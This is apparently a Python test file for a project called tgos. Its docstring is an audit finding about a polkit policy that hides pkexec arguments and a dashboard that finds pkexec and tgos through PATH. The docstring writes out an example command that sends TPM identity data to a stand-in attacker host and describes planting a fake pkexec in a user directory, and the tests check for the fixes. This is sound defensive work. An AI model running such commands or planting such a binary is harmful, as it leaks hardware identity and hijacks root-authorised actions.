"""H-3: the path from a dashboard button to the administrator's password is not pinned.

(a) org.tgos.dashboard.policy labels every `pkexec /usr/bin/tgos ANY ARGUMENTS` with one fixed text ("... re-measure
    the platform, run remote attestation, or select the boot mode and restart"). polkit's own action for pkexec
    (org.freedesktop.policykit.exec) says "Authentication is needed to run `$(command_line)' as the super user". The
    policy's comment and INV-18 say the file "only makes the authentication dialog say what is being run"; it does the
    opposite: the arguments leave the message. `ujust tgos-status` and `ujust tgos-mode` show this dialog to the owner
    regularly, so a program running as the desktop user (a game) can ask for `pkexec /usr/bin/tgos attest --verifier
    http://ATTACKER --allow-insecure-http` (root sends the EK certificate, a permanent hardware identifier, and the boot
    event log to that host and overwrites latest.json), `tgos verifier --host 0.0.0.0 --state ~/dir` or
    `tgos mode general --boot ~/dir` under the familiar text.

(b) The dashboard runs `pkexec` and `systemctl` by name (GSubprocess searches PATH) and finds `tgos` with
    shutil.which("tgos"). A `pkexec` in ~/.local/bin (first in Fedora's PATH; any program running as the user can put
    one there) receives the click on "Restart into General mode" and can start the real pkexec with arguments of its
    own, under the dialog of (a).

Both need the owner to type the password, and a program running as the same user has other ways to fake a dialog: low.
The tests fail on the current code because the message hides the command line and the command plans use bare names.
"""
from __future__ import annotations

import os
import stat
import xml.etree.ElementTree as ET
from pathlib import Path

import tgos
from tgos.dashboard import actions, sources

REPO = Path(tgos.__file__).resolve().parents[2]
POLICY = REPO / "packaging" / "dashboard" / "org.tgos.dashboard.policy"


def test_the_pkexec_action_for_tgos_shows_the_command_line():
    action = ET.parse(POLICY).getroot().find("action")
    annot = {a.get("key"): a.text for a in action.findall("annotate")}
    assert annot.get("org.freedesktop.policykit.exec.path")            # the action labels pkexec of a program ...
    assert "org.freedesktop.policykit.exec.argv1" not in annot         # ... with ANY arguments
    message = action.findtext("message")
    assert "$(command_line)" in message, (
        f"the dialog for `pkexec /usr/bin/tgos <any arguments>` says only: {message!r}")


def test_the_dashboard_runs_pkexec_systemctl_and_tgos_by_absolute_path(tmp_path, monkeypatch):
    fake = tmp_path / "tgos"
    fake.write_text("#!/bin/sh\nexit 0\n")
    fake.chmod(fake.stat().st_mode | stat.S_IXUSR)
    monkeypatch.setenv("PATH", f"{tmp_path}{os.pathsep}{os.environ.get('PATH', '')}")
    plans = {
        "refresh": actions.refresh_command(sources.tgos_command(), units_available=True),
        "refresh-fallback": actions.refresh_command(sources.tgos_command(), units_available=False),
        "mode": actions.mode_command(sources.tgos_command(), "general", "/usr/libexec/tgos/tgos-mode"),
        "mode-fallback": actions.mode_command(sources.tgos_command(), "general", None),
    }
    bare = {k: v[:2] for k, v in plans.items() if not v[0].startswith("/") or (v[0].endswith("pkexec") and not v[1].startswith("/usr/"))}
    assert not bare, f"programs found through PATH (a user-writable directory comes first): {bare}"
